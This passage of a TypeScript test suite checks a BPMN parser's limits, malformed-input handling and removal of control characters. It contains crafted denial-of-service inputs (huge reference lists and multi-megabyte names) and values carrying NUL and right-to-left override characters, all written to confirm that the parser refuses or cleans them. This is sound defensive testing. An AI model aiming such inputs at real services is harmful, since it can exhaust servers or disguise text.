      expect(result.warnings.at(-1)).toEqual({
        code: 'too-many-warnings',
        message: `${warnings - MAX_WARNINGS} more warnings omitted`,
      });
    },
    120_000,
  );

  it('reads an export of OMNITRACKER BPMN 13.1 as bpmn-moddle does', async () => {
    // every element carries <sem:documentation> with <ot:schemaObjectDescription>,
    // which bpmn-moddle does not know (BPMN MIWG test suite, "OMNITRACKER BPMN 13.1")
    const description = `<sem:documentation textFormat="application/x-ot-schemaObjectDescription">
      <ot:schemaObjectDescription><ot:translatedText lang="de"/></ot:schemaObjectDescription>
    </sem:documentation>`;
    const tasks = 540;
    const body = Array.from(
      { length: tasks },
      (_, k) =>
        `<sem:task id="_T${k}" name="Task ${k}" ot:alias="task${k}">${description}</sem:task>` +
        (k > 0
          ? `<sem:sequenceFlow id="_F${k}" sourceRef="_T${k - 1}" targetRef="_T${k}">${description}</sem:sequenceFlow>`
          : ''),
    ).join('\n');
    const shapes = Array.from(
      { length: tasks },
      (_, k) =>
        `<bpmndi:BPMNShape bpmnElement="_T${k}"><dc:Bounds x="${150 * k}" y="100" width="100" height="80"/></bpmndi:BPMNShape>`,
    ).join('\n');
    const xml = `<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<sem:definitions targetNamespace="http://www.omninet.de/bpmn/definitions/v1" xmlns:sem="${BPMN_NS}" xmlns:bpmndi="http://www.omg.org/spec/BPMN/20100524/DI" xmlns:dc="http://www.omg.org/spec/DD/20100524/DC" xmlns:ot="http://www.omninet.de/ot/bpmn/v1">
<sem:process name="WFP" ot:alias="process1" id="_P">${description}
${body}
</sem:process>
<bpmndi:BPMNDiagram name="Process"><bpmndi:BPMNPlane bpmnElement="_P">${shapes}</bpmndi:BPMNPlane></bpmndi:BPMNDiagram>
</sem:definitions>`;
    const started = performance.now();
    const result = await extract(xml);
    expect(performance.now() - started).toBeLessThan(5000);
    expect(result.facts.filter((f) => f.kind === 'task')).toHaveLength(tasks);
    expect(result.warnings[0]?.message).toBe(
      'unparsable content <ot:schemaObjectDescription> detected nested error: unrecognized element <ot:schemaObjectDescription>',
    );
    expect(result.warnings.at(-1)?.message).toBe(
      `${2 * tasks - MAX_WARNINGS} more warnings omitted`,
    );
  }, 30_000);

  it('refuses texts in an element inside a value element as bpmn-moddle does', async () => {
    // a value element's handler gives none for an element inside: its texts
    // are element warnings, and its end tag fails the parse in bpmn-moddle
    // too (the reader calls handleEnd on what it got)
    const xml = model(
      'c7',
      `<bpmn:textAnnotation id="A"><bpmn:text><b>${texts()}</b></bpmn:text></bpmn:textAnnotation>`,
    );
    expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
    const started = performance.now();
    const err = await expectRejected(xml, 'not-xml');
    expect(performance.now() - started).toBeLessThan(20_000);
    expect(err.message).toBe(
      "BPMN could not be parsed: Cannot read properties of undefined (reading 'handleEnd')",
    );
  }, 120_000);

  it.each<[string, string]>([
    ['a truncated document', ''],
    ['a wrong end tag', '</bpmn:task></bpmn:definitions>'],
  ])('refuses %s with element warnings as not-xml', async (_name, end) => {
    const xml = `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P">${'\n'.repeat(300_000)}${'<bpmn:foo/>'.repeat(200)}${end}`;
    const err = await expectRejected(xml, 'not-xml');
    expect(err.message).toMatch(/^BPMN could not be parsed: unparsable content /);
    expect(err.message).toMatch(end === '' ? /unexpected end of file$/ : /closing tag mismatch$/);
  });

  it('reads every corpus model and malformed documents as bpmn-moddle alone does, without positions', async () => {
    const settle = async (parsing: Promise<ParseResult>) => {
      try {
        const { rootElement, elementsById, warnings } = await parsing;
        return {
          root: JSON.stringify(rootElement, (key, value: unknown) =>
            key === '$parent' ? undefined : value,
          ),
          ids: Object.keys(elementsById),
          warnings: warnings.map(unlocated),
        };
      } catch (err) {
        return {
          error: err instanceof Error ? err.message : String(err),
          warnings: ((err as { warnings?: ParseWarning[] }).warnings ?? []).map(unlocated),
        };
      }
    };
    const documents = [
      model('c7', `${'<bpmn:foo/>'.repeat(3)}x<!---->y<bpmn:task id="T" /><bpmn:task id="T" />`),
      model('c7', '<bpmn:task id="1bad" /><bpmn:task id="T" a="1" a="2" />'),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text><b>x</b></bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text>a<b/>b</bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text><b><c/>x</b></bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:task id="T"><bpmn:documentation>a<b>c</b></bpmn:documentation></bpmn:task>',
      ),
      model(
        'c7',
        '<bpmn:sequenceFlow id="F" sourceRef="Q" targetRef="R"><bpmn:conditionExpression>a</bpmn:conditionExpression></bpmn:sequenceFlow>',
      ),
      model('c7', '<bpmn:task id="T"><bpmn:foo><bpmn:task id="U" />x</bpmn:foo></bpmn:task>'),
      model(
        'c7',
        '<bpmn:task id="T" /><bpmn:laneSet id="S"><bpmn:lane id="L" flowNodeRef="T T X"><bpmn:flowNodeRef>T</bpmn:flowNodeRef></bpmn:lane></bpmn:laneSet>',
      ),
      `<![CDATA[c]]>${model('c7', '')}<![CDATA[d]]>`,
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P"></bpmn:definitions>`,
    ];
    const corpus = fileURLToPath(new URL('../../../eval/corpus/', import.meta.url));
    for (const landscape of ['_sample', 'nordwind-handel', 'stadtwerke-auental']) {
      const dir = path.join(corpus, landscape, 'models');
      for (const entry of await readdir(dir, { recursive: true })) {
        if (entry.endsWith('.bpmn')) documents.push(await readFile(path.join(dir, entry), 'utf8'));
      }
    }
    expect(documents.length).toBeGreaterThan(60);
    for (const xml of documents) {
      const expected = await settle(plain.fromXML(xml));
      expect(await settle(parseBpmn(xml, 'camunda'))).toEqual(expected);
    }
  }, 60_000);
});

describe('references written in attributes (counted as elements)', () => {
  // moddle-xml splits an attribute that is a many-valued reference property
  // of the element it creates (`flowNodeRef` of a lane, `incoming` of a flow
  // node, …) at every space and resolves the references of an element in
  // quadratic time: 320,000 in one lane took 14 to 56 s, 5 MiB more than 15
  // minutes, and 5 MiB of spaces made 5.2 million empty references (1.1 GB).
  // Every space it splits at adds a reference, which counts against the
  // element limit; an attribute it reads as a string counts nothing.
  const MIB = 1024 * 1024;
  const lane = (references: string, attribute = 'flowNodeRef', declarations = '') =>
    model(
      'c7',
      `<bpmn:task id="T" /><bpmn:laneSet id="S"><bpmn:lane id="L"${declarations} ${attribute}="${references}" /></bpmn:laneSet>`,
    );
  const ids = (n: number, separator = ' ') => Array.from({ length: n }, () => 'T').join(separator);
  /**
   * References in an attribute of the root element: `extensionDefinitions`
   * is a many-valued reference of every `bpmn:BaseElement`, `bpmn:Definitions`
   * included, whose element moddle-xml then never creates.
   */
  const rootRefs = (references: string) =>
    `${PROLOG}<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="d" targetNamespace="t" extensionDefinitions="${references}"><bpmn:process id="p" /></bpmn:definitions>`;

  it.each<[string, () => string]>([
    ['320,000 references in one lane', () => lane(ids(320_000))],
    ['5 MiB of spaces in one lane', () => lane(' '.repeat(5 * MIB - 4096))],
    ['references separated by character references', () => lane(ids(60_000, '&#32;'))],
    [
      'references to incoming flows of a task',
      () => model('c7', `<bpmn:task id="T" incoming="${ids(60_000)}" />`),
    ],
    ['references in a prefixed attribute', () => lane(ids(60_000), 'bpmn:flowNodeRef')],
    // the review's reproducer: refused as not-xml, as if the parse had failed
    ['references in an attribute of the root element', () => rootRefs(ids(60_000))],
    [
      'references in an attribute of another prefix of the BPMN namespace',
      () => lane(ids(60_000), 'b:flowNodeRef', ` xmlns:b="${BPMN_NS}"`),
    ],
    [
      'references to the sources of a relationship',
      () =>
        model(
          'c7',
          '<bpmn:task id="T" />',
          `<bpmn:relationship id="R" type="t" source="${ids(60_000)}" target="T" />`,
        ),
    ],
  ])(
    'refuses %s before resolving them',
    async (_name, body) => {
      const xml = body();
      expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
      const started = performance.now();
      const err = await expectRejected(xml, 'too-many-elements');
      expect(performance.now() - started).toBeLessThan(2000);
      expect(err.message).toMatch(
        /^BPMN file has more than 50000 XML elements and references listed in attributes \(\d+ elements and more than \d+ references\)$/,
      );
    },
    30_000,
  );

  it('reads references on the root element within the limit as without the count, and refuses them past it as too-many-elements', async () => {
    const { elements } = scanXml(rootRefs('T'), DEFAULT_PARSE_LIMITS.maxElements);
    const maxElements = elements + 100;
    const within = rootRefs(ids(101));
    const plain = new BpmnModdle({ camunda });
    const { warnings } = await plain.fromXML(within, 'bpmn:Definitions');
    // unresolved references are warnings, as on main
    expect(warnings.length).toBeGreaterThan(0);
    const result = await extract(within, { limits: { maxElements } });
    expect(result.warnings.map((w) => w.code)).toContain('parse-warning');
    expect(result).toEqual(await extract(within));
    const err = await expectRejected(rootRefs(ids(102)), 'too-many-elements', {
      limits: { maxElements },
    });
    expect(err.message).toBe(
      `BPMN file has more than ${maxElements} XML elements and references listed in attributes (${elements} elements and more than 100 references)`,
    );
  });

  it('counts them with the elements, up to the element limit', async () => {
    const xml = (n: number) => lane(ids(n));
    const { elements } = scanXml(xml(1), DEFAULT_PARSE_LIMITS.maxElements);
    const maxElements = elements + 100;
    // a reference beyond the first of each attribute counts as an element
    const result = await extract(xml(101), { limits: { maxElements } });
    expect(factOf(result, 'lane', 'L').attrs.flowNodeRefs).toEqual(ids(101).split(' '));
    const err = await expectRejected(xml(102), 'too-many-elements', { limits: { maxElements } });
    expect(err.message).toBe(
      `BPMN file has more than ${maxElements} XML elements and references listed in attributes (${elements} elements and more than 100 references)`,
    );
    // references written as elements are elements
    const written = (n: number) =>
      model(
        'c7',
        `<bpmn:task id="T" /><bpmn:laneSet id="S"><bpmn:lane id="L">${'<bpmn:flowNodeRef>T</bpmn:flowNodeRef>'.repeat(n)}</bpmn:lane></bpmn:laneSet>`,
      );
    const lanes = await extract(written(20_000));
    expect(factOf(lanes, 'lane', 'L').attrs.flowNodeRefs).toHaveLength(20_000);
  }, 30_000);

  // Attributes that share the local name of a many-valued reference
  // property somewhere in the loaded packages, but which moddle-xml reads as
  // a string: a property of another type (`source` and `target` of
  // `bpmn:Relationship` are references, of `zeebe:Input` or `camunda:In`
  // FEEL and variable names), an attribute of another namespace, an
  // attribute the element's type does not have, an element of an unknown
  // namespace. Camunda 8 models carry FEEL with spaces in every mapping.
  const value = ids(1_000);
  const mappings = (engine: 'c7' | 'c8') =>
    engine === 'c8'
      ? `<bpmn:serviceTask id="T"><bpmn:extensionElements><zeebe:ioMapping><zeebe:input source="= ${value}" target="${value}" /><zeebe:output source="= ${value}" target="${value}" /></zeebe:ioMapping></bpmn:extensionElements></bpmn:serviceTask>`
      : `<bpmn:callActivity id="T" calledElement="billing"><bpmn:extensionElements><camunda:in source="${value}" target="${value}" /><camunda:out source="${value}" target="${value}" /></bpmn:extensionElements></bpmn:callActivity>`;
  const SPLIT_CASES: Array<[name: string, engine: 'c7' | 'c8', xml: string, split: number]> = [
    ['the flow nodes of a lane', 'c7', lane(value), 999],
    ['the prefixed flow nodes of a lane', 'c7', lane(value, 'bpmn:flowNodeRef'), 999],
    [
      'the incoming flows of a task',
      'c7',
      model('c7', `<bpmn:task id="T" incoming="${value}" />`),
      999,
    ],
    [
      'the sources and targets of a relationship',
      'c7',
      model(
        'c7',
        '<bpmn:task id="T" />',
        `<bpmn:relationship id="R" type="t" source="${value}" target="${value}" />`,
      ),
      2 * 999,
    ],
    ['the FEEL of Zeebe input and output mappings', 'c8', model('c8', mappings('c8')), 0],
    ['the variables of Camunda 7 call mappings', 'c7', model('c7', mappings('c7')), 0],
    [
      'an attribute of another namespace on a lane',
      'c7',
      lane(value, 'x:flowNodeRef', ' xmlns:x="urn:x"'),
      0,
    ],
    [
      'an attribute a task does not have',
      'c7',
      model('c7', `<bpmn:task id="T" flowNodeRef="${value}" />`),
      0,
    ],
    [
      'an element of an unknown namespace',
      'c7',
      model(
        'c7',
        `<bpmn:task id="T"><bpmn:extensionElements><x:y xmlns:x="urn:x" x:flowNodeRef="${value}" incoming="${value}" /></bpmn:extensionElements></bpmn:task>`,
      ),
      0,
    ],
  ];

  it.each(SPLIT_CASES)(
    'counts in %s what moddle-xml splits off, nothing else',
    async (_name, engine, xml, split) => {
      const extension = engine === 'c8' ? 'zeebe' : 'camunda';
      const plain = new BpmnModdle(engine === 'c8' ? { zeebe } : { camunda });
      const { references } = await plain.fromXML(xml, 'bpmn:Definitions');
      const made = (references as Array<{ id?: unknown }>).filter((r) => r.id === 'T').length;
      // every split attribute makes one reference per space and one more
      expect(made).toBe(split === 0 ? 0 : split + split / 999);
      const guard = new ParseGuard();
      await parseBpmn(xml, extension, guard);
      expect(guard.references).toBe(split);
      // at an allowance of none, read exactly as without a limit when nothing is split
      const { elements } = scanXml(xml, DEFAULT_PARSE_LIMITS.maxElements);
      if (split === 0) {
        expect(await extract(xml, { limits: { maxElements: elements } })).toEqual(
          await extract(xml),
        );
      } else {
        await expectRejected(xml, 'too-many-elements', { limits: { maxElements: elements } });
      }
    },
  );

  it('reads and amends a Camunda 8 export as large as the element limit allows, FEEL mappings included', async () => {
    // a Camunda Modeler export of a chain of service tasks, each with a job
    // type and FEEL input and output mappings, with the diagram (the branch
    // counted every space of the FEEL as a reference and refused it)
    const feel = [
      '=if order.total &gt; 100 then &#34;gold&#34; else &#34;standard&#34;',
      '={ &#34;id&#34;: order.id, &#34;items&#34;: order.items, &#34;customer&#34;: customer.id }',
      '=count(order.items) &gt; 0 and order.status = &#34;open&#34;',
    ];
    const tasks = 3_100;
    const body: string[] = [
      '<bpmn:startEvent id="Start" name="Auftrag eingegangen"><bpmn:outgoing>Flow_0</bpmn:outgoing></bpmn:startEvent>',
    ];
    const shapes: string[] = [];
    for (let i = 0; i < tasks; i++) {
      body.push(
        `<bpmn:serviceTask id="Task_${i}" name="Schritt ${i} prüfen">`,
        '  <bpmn:extensionElements>',
        `    <zeebe:taskDefinition type="order-step-${i % 50}" retries="3" />`,
        '    <zeebe:ioMapping>',
        ...feel.map((source, k) => `      <zeebe:input source="${source}" target="in${k}" />`),
        `      <zeebe:output source="=result.items[item.status = &#34;open&#34;]" target="out${i}" />`,
        '    </zeebe:ioMapping>',
        '  </bpmn:extensionElements>',
        `  <bpmn:incoming>Flow_${i}</bpmn:incoming>`,
        `  <bpmn:outgoing>Flow_${i + 1}</bpmn:outgoing>`,
        '</bpmn:serviceTask>',
        `<bpmn:sequenceFlow id="Flow_${i}" sourceRef="${i === 0 ? 'Start' : `Task_${i - 1}`}" targetRef="Task_${i}" />`,
      );
      shapes.push(
        `<bpmndi:BPMNShape id="Task_${i}_di" bpmnElement="Task_${i}"><dc:Bounds x="${240 + i * 160}" y="80" width="100" height="80" /></bpmndi:BPMNShape>`,
        `<bpmndi:BPMNEdge id="Flow_${i}_di" bpmnElement="Flow_${i}"><di:waypoint x="${188 + i * 160}" y="120" /><di:waypoint x="${240 + i * 160}" y="120" /></bpmndi:BPMNEdge>`,
      );
    }
    body.push(
      `<bpmn:sequenceFlow id="Flow_${tasks}" sourceRef="Task_${tasks - 1}" targetRef="End" />`,
      `<bpmn:endEvent id="End" name="Auftrag erledigt"><bpmn:incoming>Flow_${tasks}</bpmn:incoming><bpmn:messageEventDefinition id="End_med" messageRef="Done" /></bpmn:endEvent>`,
    );
    const xml = model(
      'c8',
      body.join('\n'),
      `<bpmn:message id="Done" name="Auftrag erledigt" />
<bpmndi:BPMNDiagram id="Diagram" xmlns:di="http://www.omg.org/spec/DD/20100524/DI"><bpmndi:BPMNPlane id="Plane" bpmnElement="Process_1">
${shapes.join('\n')}
</bpmndi:BPMNPlane></bpmndi:BPMNDiagram>`,
    );
    const { elements } = scanXml(xml, DEFAULT_PARSE_LIMITS.maxElements);
    expect(elements).toBeGreaterThan(0.95 * DEFAULT_PARSE_LIMITS.maxElements);
    expect(Buffer.byteLength(xml)).toBeLessThan(DEFAULT_PARSE_LIMITS.maxBytes);
    // more spaces in attributes that share a reference's local name than the allowance
    const spaces = [...xml.matchAll(/ (?:source|target)="([^"]*)"/g)].reduce(
      (n, [, v]) => n + (v ?? '').split(' ').length - 1,
      0,
    );
    expect(spaces).toBeGreaterThan(DEFAULT_PARSE_LIMITS.maxElements - elements);

    const result = await extract(xml);
    expect(result.engine).toBe('c8');
    expect(result.warnings).toEqual([]);
    expect(result.facts.filter((f) => f.kind === 'task')).toHaveLength(tasks);
    const amendable = await readAmendable(xml, { modelKey: MODEL_KEY });
    expect(amendable.fields.map((f) => f.elementId)).toContain('Start');
    const amended = await applyAmendments(
      xml,
      [{ id: 'mam_start', elementId: 'Start', op: 'event-name', after: 'Auftrag angenommen' }],
      { modelKey: MODEL_KEY },
    );
    expect(amended.outcomes.map((o) => o.status)).toEqual(['applied']);
    expect(factOf(amended.extraction, 'evt_start', 'Start').label).toBe('Auftrag angenommen');
  }, 60_000);
});

describe('names that many elements reference (read once)', () => {
  // A message, signal or data store may be referenced by any number of
  // elements, and its name may be as long as the document: extractFacts
  // sanitized it again for every element that references it (1,000 receive
  // tasks and a 5 MiB name took 19 to 36 s, 30,000 tasks 534 s), and
  // searched a message's extension values for each (24,000 tasks and 25,900
  // values: 183 s). It reads each once now.
  const name = 'a'.repeat(4 * 1024 * 1024);
  const tasks = 1000;
  const each = (body: (i: number) => string) =>
    Array.from({ length: tasks }, (_, i) => body(i)).join('');
  const timed = async (xml: string): Promise<ExtractResult> => {
    expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
    const started = performance.now();
    const result = await extract(xml);
    // 0.1 to 0.5 s here; reading the name anew for every element took 4 to 19 s
    expect(performance.now() - started).toBeLessThan(2000);
    return result;
  };

  it.each<[string, () => string, FactKind, 'messageName' | 'signalName' | null]>([
    [
      'receive tasks of one message',
      () =>
        model(
          'c7',
          each((i) => `<bpmn:receiveTask id="T${i}" messageRef="M" />`),
          `<bpmn:message id="M" name="${name}" />`,
        ),
      'msg_catch',
      'messageName',
    ],
    [
      'throw events of one signal',
      () =>
        model(
          'c7',
          each(
            (i) =>
              `<bpmn:intermediateThrowEvent id="T${i}"><bpmn:signalEventDefinition signalRef="M" /></bpmn:intermediateThrowEvent>`,
          ),
          `<bpmn:signal id="M" name="${name}" />`,
        ),
      'sig_throw',
      'signalName',
    ],
    [
      'message flows of one message',
      () =>
        model(
          'c7',
          each((i) => `<bpmn:task id="T${i}" />`),
          `<bpmn:message id="M" name="${name}" /><bpmn:collaboration id="C"><bpmn:participant id="Pa" processRef="Process_1" />${each((i) => `<bpmn:messageFlow id="F${i}" sourceRef="T${i}" targetRef="T${i}" messageRef="M" />`)}</bpmn:collaboration>`,
        ),
      'message_flow',
      'messageName',
    ],
    [
      'references of one data store',
      () =>
        model(
          'c7',
          each((i) => `<bpmn:dataStoreReference id="T${i}" dataStoreRef="M" />`),
          `<bpmn:dataStore id="M" name="${name}" />`,
        ),
      'data_store',
      null,
    ],
  ])('reads the name of %s once', async (_name, xml, kind, attr) => {
    const result = await timed(xml());
    const facts = result.facts.filter((f) => f.kind === kind);
    expect(facts).toHaveLength(tasks);
    for (const fact of facts) {
      if (attr === null) {
        expect(fact.label).toBe(name.slice(0, MAX_LABEL_LENGTH));
      } else {
        expect(fact.keyRaw).toBe(name.slice(0, MAX_KEY_LENGTH));
        expect(fact.attrs[attr]).toBe(name.slice(0, MAX_KEY_LENGTH));
      }
    }
  });

  it('searches the extension values of one message once', async () => {
    const values = 6000;
    const xml = definitions(
      'c8',
      `<bpmn:message id="M" name="M"><bpmn:extensionElements>${'<x:y xmlns:x="urn:x" />'.repeat(values)}<zeebe:subscription correlationKey="=key" /></bpmn:extensionElements></bpmn:message>
${process(Array.from({ length: 6000 }, (_, i) => `<bpmn:receiveTask id="T${i}" messageRef="M" />`).join(''))}`,
    );
    const result = await timed(xml);
    const facts = result.facts.filter((f) => f.kind === 'msg_catch');
    expect(facts).toHaveLength(6000);
    expect(new Set(facts.map((f) => f.attrs.correlationKey))).toEqual(new Set(['=key']));
  }, 30_000);

  it('gives the facts each element would give with a copy of its own', async () => {
    const shared = (engine: 'c7' | 'c8', name: string) => {
      const subscription =
        engine === 'c8'
          ? '<bpmn:extensionElements><zeebe:subscription correlationKey="=id" /></bpmn:extensionElements>'
          : '';
      const copies = (n: number) =>
        Array.from(
          { length: n },
          (_, i) => `<bpmn:message id="M${i}" name="${name}">${subscription}</bpmn:message>`,
        ).join('');
      const tasks = (ref: (i: number) => string) =>
        Array.from(
          { length: 3 },
          (_, i) =>
            `<bpmn:receiveTask id="R${i}" messageRef="${ref(i)}" /><bpmn:intermediateCatchEvent id="E${i}"><bpmn:messageEventDefinition messageRef="${ref(i)}" /></bpmn:intermediateCatchEvent>`,
        ).join('');
      return [
        model(
          engine,
          tasks(() => 'M0'),
          copies(1),
        ),
        model(
          engine,
          tasks((i) => `M${i}`),
          copies(3),
        ),
      ];
    };
    for (const engine of ['c7', 'c8'] as const) {
      for (const name of [
        'Bestellung eingegangen',
        '${order}',
        '= order.id',
        `x${'y'.repeat(1200)}`,
        ' ',
      ]) {
        const [one, copies] = shared(engine, name);
        const a = await extract(one!);
        const b = await extract(copies!);
        expect(a.facts, `${engine} ${name.slice(0, 20)}`).toEqual(b.facts);
        expect(a.warnings).toEqual(b.warnings);
      }
    }
  });
});

describe('parse warnings beyond MAX_WARNINGS', () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  // A message can quote a whole start tag, and reading it copies it whole:
  // only the warnings extractFacts reports are read, the rest counted.
  it('reads the messages of the first MAX_WARNINGS only', async () => {
    // the class behind the export, whose instances moddle.ts parses with
    const prototype = Object.getPrototypeOf(new BpmnModdle()) as BpmnModdle;
    const fromXml = Reflect.get<BpmnModdle, 'fromXML'>(prototype, 'fromXML');
    let read = 0;
    vi.spyOn(prototype, 'fromXML').mockImplementation(async function (this: BpmnModdle, ...args) {
      const result = await fromXml.apply(this, args);
      const message = (i: number): ParseWarning => ({
        get message() {
          read++;
          return `warning ${i}`;
        },
      });
      return {
        ...result,
        warnings: Array.from({ length: 3 * MAX_WARNINGS }, (_, i) => message(i)),
      };
    });
    const result = await extract(model('c7', '<bpmn:task id="T" />'));
    expect(read).toBe(MAX_WARNINGS);
    expect(result.warnings).toHaveLength(MAX_WARNINGS + 1);
    expect(result.warnings[0]).toEqual({ code: 'parse-warning', message: 'warning 0' });
    expect(result.warnings.at(-1)).toEqual({
      code: 'too-many-warnings',
      message: `${2 * MAX_WARNINGS} more warnings omitted`,
    });
  });
});

describe('the reader this follows (saxen and moddle-xml)', () => {
  // markup-warnings.ts follows saxen's tokenizer, moddle.ts moddle-xml's
  // Reader; only bpmn-moddle is pinned in package.json. Another release of
  // either fails here first: check both files against it, then update.
  it('is the release installed', () => {
    const versionOf = (pkg: string, from: string) =>
      (createRequire(from)(`${pkg}/package.json`) as { version: string }).version;
    const require = createRequire(import.meta.url);
    const moddleXml = createRequire(require.resolve('bpmn-moddle')).resolve('moddle-xml');
    expect({
      saxen: versionOf('saxen', moddleXml),
      'moddle-xml': versionOf('moddle-xml', require.resolve('bpmn-moddle')),
    }).toEqual(FOLLOWED_READER);
  });

  it.each(MARKUP_CASES)(
    'gives the warnings and quotes counted for %j',
    async (xml, warnings, quoted) => {
      expect(await readerCost(xml)).toMatchObject({ warnings, quoted });
    },
  );

  it.each(NAMESPACE_CASES)(
    'copies at most the namespace entries counted for %j',
    async (xml, counted, copied) => {
      expect((await readerCost(xml)).namespaceCopies).toBe(copied);
      expect(copied).toBeLessThanOrEqual(counted);
    },
  );
});

describe('malformed input', () => {
  it.each([
    ['empty input', ''],
    ['plain text', 'garbage'],
    ['an unterminated comment', `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><!-- never closed`],
    [
      'an unterminated CDATA section',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><![CDATA[ never closed`,
    ],
    ['an unterminated root tag', `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"`],
    [
      'markup that cannot start a tag',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}">< bpmn:process/></bpmn:definitions>`,
    ],
    [
      'mismatched closing tags',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><bpmn:process id="P"></bpmn:definitions>`,
    ],
  ])('rejects %s as not-xml', async (_name, xml) => {
    await expectRejected(xml, 'not-xml');
  });

  it('rejects bytes that are not UTF-8', async () => {
    const latin1 = Uint8Array.from([
      ...new TextEncoder().encode(`<bpmn:definitions xmlns:bpmn="${BPMN_NS}" name="`),
      0xe4,
      0x22,
      0x2f,
      0x3e,
    ]);
    const err = await expectRejected(latin1, 'not-xml');
    expect(err.message).toContain('UTF-8');
    // the cause, structured, so a caller can name the remedy (UX-SIMPLIFICATION.md §3.9 item 5)
    expect(err.encoding).toBe('not-utf-8');
  });

  it('rejects UTF-16, naming the encoding as the cause', async () => {
    const le = await expectRejected(Uint8Array.from([0xff, 0xfe, 0x3c, 0x00]), 'not-xml');
    const be = await expectRejected(Uint8Array.from([0xfe, 0xff, 0x00, 0x3c]), 'not-xml');
    expect([le.encoding, be.encoding]).toEqual(['utf-16', 'utf-16']);
  });

  it('names no encoding where the markup is the cause', async () => {
    const err = await expectRejected(`<bpmn:definitions xmlns:bpmn="${BPMN_NS}">`, 'not-xml');
    expect(err.encoding).toBeUndefined();
  });
});

describe('not BPMN', () => {
  it.each([
    ['a foreign root element', '<foo/>'],
    ['definitions of another namespace', '<x:definitions xmlns:x="urn:other" />'],
    ['definitions without namespace', '<definitions><process id="P" /></definitions>'],
    ['a BPMN element other than definitions', `<bpmn:process xmlns:bpmn="${BPMN_NS}" id="P" />`],
  ])('rejects %s', async (_name, xml) => {
    await expectRejected(xml, 'not-bpmn');
  });
});

describe('model key', () => {
  it.each(['', 'Billing/Dunning', 'a//b', '/a', 'a/', 'a b', 'a#b'])(
    'rejects %j',
    async (modelKey) => {
      await expectRejected(model('c7', ''), 'invalid-model-key', { modelKey });
    },
  );
});

/** Control characters and bidi formatting characters (the documentation's `\n` is removed first). */
const UNSAFE = /[\p{Cc}\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/u;

/** Every string anywhere in `value` (keys included), with its path. */
function strings(value: unknown, at = '$'): Array<[string, string]> {
  if (typeof value === 'string') return [[at, value]];
  if (Array.isArray(value)) return value.flatMap((v, i) => strings(v, `${at}[${i}]`));
  if (typeof value === 'object' && value !== null) {
    return Object.entries(value).flatMap(([k, v]) => [
      [`${at}.<key>`, k] as [string, string],
      ...strings(v, `${at}.${k}`),
    ]);
  }
  return [];
}

function expectNoUnsafeCharacters(result: ExtractResult): void {
  const unsafe = strings(result).filter(([, s]) => UNSAFE.test(s.replaceAll('\n', '')));
  expect(unsafe).toEqual([]);
}

/** NUL, a right-to-left override and SOH, as XML character references. */
const JUNK = '&#0;&#x202E;&#1;';

describe('control and bidi characters in attribute values', () => {
  it('strips them from C7 call attributes (binding, version, version tag, tenant)', async () => {
    const result = await extract(
      model(
        'c7',
        `<bpmn:callActivity id="Call_1" name="Rechnung${JUNK}" calledElement="Process_Billing${JUNK}"
           camunda:calledElementBinding="version${JUNK}" camunda:calledElementVersion="1${JUNK}2"
           camunda:calledElementVersionTag="${JUNK}" camunda:calledElementTenantId="t${JUNK}x" />`,
      ),
    );
    const call = factOf(result, 'call', 'Call_1');
    expect(call.label).toBe('Rechnung');
    expect(call.keyRaw).toBe('Process_Billing');
    expect(call.attrs).toMatchObject({ binding: 'version', version: '12', tenantId: 'tx' });
    expect(call.attrs).not.toHaveProperty('versionTag');
    expect(result.warnings).toEqual([]);
    expectNoUnsafeCharacters(result);
  });

  it('strips them from a C8 correlation key and binding type', async () => {
    const result = await extract(
      definitions(
        'c8',
        `${process(`<bpmn:receiveTask id="Receive_1" messageRef="Message_1" />
           <bpmn:callActivity id="Call_1"><bpmn:extensionElements>
             <zeebe:calledElement processId="billing${JUNK}" bindingType="deployment${JUNK}" versionTag="v1${JUNK}" />
           </bpmn:extensionElements></bpmn:callActivity>`)}
         <bpmn:message id="Message_1" name="Zahlung${JUNK}"><bpmn:extensionElements>
           <zeebe:subscription correlationKey="=order${JUNK}.id" />
         </bpmn:extensionElements></bpmn:message>`,
      ),
    );
    expect(factOf(result, 'msg_catch', 'Receive_1').attrs).toMatchObject({
      messageName: 'Zahlung',
      correlationKey: '=order.id',
    });
    expect(factOf(result, 'call', 'Call_1')).toMatchObject({
      keyRaw: 'billing',
      attrs: { binding: 'deployment', versionTag: 'v1' },
    });
    expectNoUnsafeCharacters(result);
  });

  it('treats a name of nothing but control characters as missing', async () => {
    const result = await extract(
      model(
        'c7',
        `<bpmn:intermediateThrowEvent id="Throw_1" name="Zahlung eingegangen">
           <bpmn:messageEventDefinition messageRef="Message_1" />
         </bpmn:intermediateThrowEvent>`,
        `<bpmn:message id="Message_1" name="${JUNK}" />`,
      ),
    );
    const fact = factOf(result, 'msg_throw', 'Throw_1');
    expect(fact.keyRaw).toBe('Zahlung eingegangen');
    expect(fact.attrs).not.toHaveProperty('messageName');
  });

  const CORPUS_DIR = fileURLToPath(new URL('../../../eval/corpus/', import.meta.url));
  /** Free-text attributes that end up in labels, keys or attrs. */
  const TEXT_ATTRIBUTE =
    /(\s(?:name|calledElement|camunda:calledElement\w*|processId|bindingType|versionTag|correlationKey)=")([^"]*)"/g;

  it('extracts every corpus model with junk in every text attribute exactly like the clean model', async () => {
    const files: string[] = [];
